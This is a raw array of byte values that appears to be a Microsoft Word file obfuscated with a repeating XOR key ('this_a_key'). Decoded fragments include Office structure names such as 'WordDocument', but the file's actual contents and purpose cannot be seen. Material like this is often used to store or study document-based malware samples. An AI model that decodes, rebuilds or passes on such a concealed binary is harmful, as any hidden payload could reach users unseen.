  104, 125, 113, 102,  17,  47,  64,  39, 125,  97,
  105, 116, 118,  58,  65, 124,  95, 104, 101, 121,
   63, 107, 105, 115, 217,  98,  95, 107, 101, 135,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  93,  20,  94, 105, 101, 122,
  116, 104,  34, 112,  95,  97, 161, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  94, 107, 101, 120,
  122, 104, 102, 115,  87,  97,  94, 107,  46, 121,
  123, 104, 105, 115,  95,  97,  99, 107, 101,  57,
  133, 151, 107, 115,  99,  97,  89,  37,  10,  11,
   25,   9,   5, 115, 126,  97,  95, 107, 106, 100,
  116,  97, 137, 114, 159,  98, 255, 110, 229, 126,
   20,  97,  41, 120, 127, 108,  95, 100, 133, 105,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  114, 104,  52, 112,  95,   0,  86, 111, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97, 125, 107,  36,  57,
  134, 151, 200, 115, 125,  97,  73,  47,   0,  31,
   21,  29,   5,   7, 127,  49,  62,  25,   4,  30,
    6,   9,  25,  27, 127,  39,  48,   5,  17, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  20,  97,  95, 107, 102, 121,
  139, 151, 150, 140,  92,  97, 160, 148, 154, 134,
  117, 104, 109,  83, 160, 158,  94, 107, 101, 121,
  116, 104,  34, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  20, 107, 101, 121,
  116, 107, 169,  82,  56,  99,  95, 104, 101, 121,
  242, 107, 105, 115,  93,  97,  95, 104, 101, 121,
   63, 107, 105, 115,  92,  97,  24, 107, 102,   0,
   29,   6,  98,  48, 101,  61,  57,  90,  81,  30,
   90,  12,   6,   7,  92,  24,  54,   5,  85,  58,
   78,  52,  62,  58,  17,  47,  11,  55,  53,  11,
   27,  14,   0,  31,  58,  18,   3,  42,   1,  20,
   29,   6,   0,   0,  43,  19,  62,  31,  10,  11,
   40,  44,  12,   0,  52,  21,  48,  27,  57,  31,
   69,  92,  14,  93,  59,  14,  43, 148, 100, 120,
  116,  61,  68, 115,  95,  97,  95, 148, 154,  50,
  119, 104, 105,  72,  95,  97,  95, 104, 101, 121,
  116,  35, 106, 115,  95, 113,  86, 107,  97,  31,
   69,  92,  14, 114,  95, 112,  94, 107, 101, 121,
  112,  46,  88,  71,  24,  97,  31, 106, 229, 120,
  116,  87, 105, 115,  95,  94,  95, 107, 101, 113,
  116,  92, 104,  71,  94,  94,  95, 107, 101, 121,
  116, 104, 105,  76,  95,  97,  95, 106,  96, 121,
   33, 233,  10,  75,  95,  99,  67, 107, 101, 121,
  116, 104, 105, 115,  21,  97,  95, 107,  46, 121,
  116, 104,  89, 115,  95,  98,  95, 107, 100, 121,
   68, 104,  35, 112,  95,  97,  95, 107,  38, 121,
   97, 126, 249, 114,  95,  97,  11,   2,   8,  28,
    7,  72,  39,  22,  40,  65,  13,   4,   8,  24,
   26, 104, 101, 101, 207,  96,  93, 107,  54,   0,
   25,  10,   6,  31,  95, 106, 121, 251, 100, 121,
  116,  41,  27,  26,  62,  13,  95, 122,  80, 233,
  117, 104, 105,  48,  48,  20,  45,   2,   0,  11,
   84,  38,  12,   4,  95,  67,  95, 111, 101,  72,
  124, 224, 113, 115,  95, 177,  93, 107, 101,  17,
  117, 104, 105, 115,  95, 197, 211, 252, 162, 209,
  248, 255, 174, 115,  95,  97,  95, 110, 101, 122,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 111, 101, 250,
  100, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95,  79, 102, 121,
  116, 104, 105, 108,  95,  97,  95,  99,  54,  12,
   22,  72,  36,  50,  22,  47,  95, 107, 101, 121,
  119,  17,   0,  29,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  13,  97,  48, 107,  10, 121,
    0, 104,  73, 115,  26,  97,  49, 107,  17, 121,
    6, 104,  16, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 115, 121,
  113, 104, 150, 140, 160, 158, 160, 148, 154, 134,
  119, 104, 105, 115,  95, 104,  93, 107, 101, 121,
  116, 104, 169, 115,  95,  97,  95, 107, 101,  63,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104,   9,  86, 231, 168, 176,  17, 178, 120,
  100, 104, 105, 115, 223, 109,  95, 107, 101, 121,
  116, 104, 104, 115,  28,  97,  48, 107,   8, 121,
    4, 104,  38, 115,  61,  97,  53, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  77, 107, 103, 120,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104,   7, 115,  95,  97,  95, 107, 101, 121,
   35, 104,   6, 115,  45,  97,  59, 107,  33, 121,
   27, 104,  10, 115,  42,  97,  50, 107,   0, 121,
   26, 104,  29, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  69,  97,  93, 106, 154, 134,
  139, 151, 109, 115,  95,  97, 160, 148, 154, 134,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  93, 107, 101, 121,
   38,  98, 105, 115,  95,  97,  95, 107,  42, 121,
   22, 104,   3, 115,  58,  97,  60, 107,  17, 121,
   36, 104,   6, 115,  48,  97,  51, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 127, 115,  94,  96,  94, 107, 101, 121,
  118, 104, 105, 115, 160, 158, 160, 148, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107,  69, 185,
  190, 196, 134,   9, 136,  96, 127, 171, 175, 213,
  155,  18, 190, 114,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  121, 104, 105, 115, 162, 158, 160, 148, 155, 134,
  139, 151, 151, 140, 160, 158,  77, 107, 101, 121,
  101, 104, 105, 115,  80,  97,  95, 107, 118, 121,
  116, 104, 125, 115,  95,  97,  74, 107, 101, 121,
  138, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148,  96, 121,
   39, 104,  28, 115,  50,  97,  50, 107,   4, 121,
    6, 104,  16, 115,  22,  97,  49, 107,   3, 121,
   27, 104,  27, 115,  50,  97,  62, 107,  17, 121,
   29, 104,   6, 115,  49,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104,  65, 115,  93,  97, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  79,  97,  95, 107,  35, 120,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  117, 104, 105, 115, 161, 158, 160, 148, 102, 121,
  116, 104, 109, 115,  95,  97,  90, 107, 101, 121,
  114, 104, 105, 115,  88,  97,  95, 107, 109, 121,
  116, 104,  96, 115,  95,  97,  85, 107, 101, 121,
  127, 104, 105, 115,  83,  97,  95, 107, 104, 121,
  116, 104, 103, 115,  95,  97,  80, 107, 101, 121,
   98, 104, 105, 115,  78,  97,  95, 107, 119, 121,
  116, 104, 122, 115,  95,  97,  75, 107, 101, 121,
   97, 104, 105, 115, 161, 158, 160, 148, 114, 121,
  116, 104, 113, 115,  95,  97,  70, 107, 101, 121,
  110, 104, 105, 115,  68,  97,  95, 107, 121, 121,
  116, 104, 116, 115,  95,  97,  65, 107, 101, 121,
  107, 104, 105, 115, 127,  97,  95, 107,  68, 121,
  116, 104,  75, 115,  95,  97, 124, 107, 101, 121,
   80, 104, 105, 115, 122,  97,  95, 107,  67, 121,
  116, 104,  78, 115,  95,  97, 119, 107, 101, 121,
   93, 104, 105, 115, 117,  97,  95, 107,  78, 121,
  116, 104,  69, 115,  95,  97, 114, 107, 101, 121,
   90, 104, 105, 115, 112,  97,  95, 107,  85, 121,
  116, 104,  88, 115,  95,  97, 161, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 150, 140, 160, 158, 160, 148, 154, 134,
  139, 151, 151, 140,  95,  97,  91, 107, 103, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  94, 107, 101, 121,
  148, 237, 246, 129, 166,  46,  55, 123, 206, 232,
  124, 104,  66,  84, 236, 184, 111, 107, 101, 121,
   98, 105, 105, 115,  85,  97,  95, 107,  98, 121,
  116, 104, 241, 115,  95,  97,  93, 107, 101, 121,
  218, 104, 105, 115,  87,  97,  95, 107, 218, 121,
  116, 104, 104, 115,  95,  97, 148, 107, 101, 121,
  123, 104, 105, 115, 142,  97,  95, 107, 117, 121,
  116, 104, 176, 115,  95,  97,  77, 107, 101, 121,
  149, 104, 105, 115,  81,  97,  95, 107, 153, 121,
  116, 104,  96, 115,  95,  97,  91, 106, 101, 121,
  103, 104, 105, 115,  81,  96,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 119, 115,  95,  97,  81, 107, 101, 121,
   55,  82,  53,  61,  48,  19,  50,  10,   9,  87,
   16,   7,  29, 115,  65,  97,  95, 107, 108, 121,
  116, 104,  58,   6,  61,  65,  18,  42,  44,  55,
  116, 118, 105, 115,  95, 101,  95, 107, 101,   0,
   29,   6, 105, 113,  95,  97,  95, 143,  97, 122,
  116, 104, 105, 115,  95,  97,  95, 104, 101, 121,
  116, 104, 105, 115,  95, 127,  95, 107, 101, 106,
  116, 104, 105,  62,  54,   2,  45,   4,  22,  22,
   18,  28,  73,  36,  48,  19,  59,  75,  83,  87,
   68, 104, 106, 115,  95,  97,  95, 107, 101, 121,
  106, 104, 105, 115,  93,  97,  95, 107,  83, 121,
  119, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  75,  59,  78,  48,
   67,  94,  69,  94,  22,  87,  27,  66,   5,  21,
   16,  11,  32,  57,  89, 204, 119,  44,  99,  50,
   53,  36,  35,  37,  74,  46,  23,  34,  46,  48,
   59,  39, 105,  60,  19, 120,  64, 107, 124, 103,
   61, 116, 105, 102,  71, 116,  17, 107,  43, 102,
   56, 112, 105, 107,  66, 125,  64,  34, 123, 100,
   96,  56,  66,  58, 104,  87,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  94,  97, 161, 148, 102, 115,
  116, 104, 150, 140, 160, 158,  95,  98, 103, 121,
  116, 104, 105, 115, 159,  97,  95, 107, 101, 121,
  116,  46, 117, 115,  95,  97,  18,   2,   6,  11,
   27,  27,   6,  21,  43,  65,   8,   4,  23,  29,
   84,  94,  71,  67, 127,  37,  48,   8,  16,  20,
   17,   6,  29, 115,  85,  97,  95, 107,  40,  42,
   35,   7,  27,  23,  27,  14,  60, 107, 117, 121,
  116, 104,  62,  28,  45,   5, 113,  47,  10,  26,
    1,   5,  12,  29,  43,  79, 105, 107, 145,  64,
  198,  25, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 181, 214,  55,  97,  26, 171, 108, 125,
  116, 104,  92, 115,  58,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 104, 101, 121,
   63, 107, 105, 115,  13, 107,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  20,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
  116, 104, 105, 115,  95,  97,  95, 107, 101, 121,
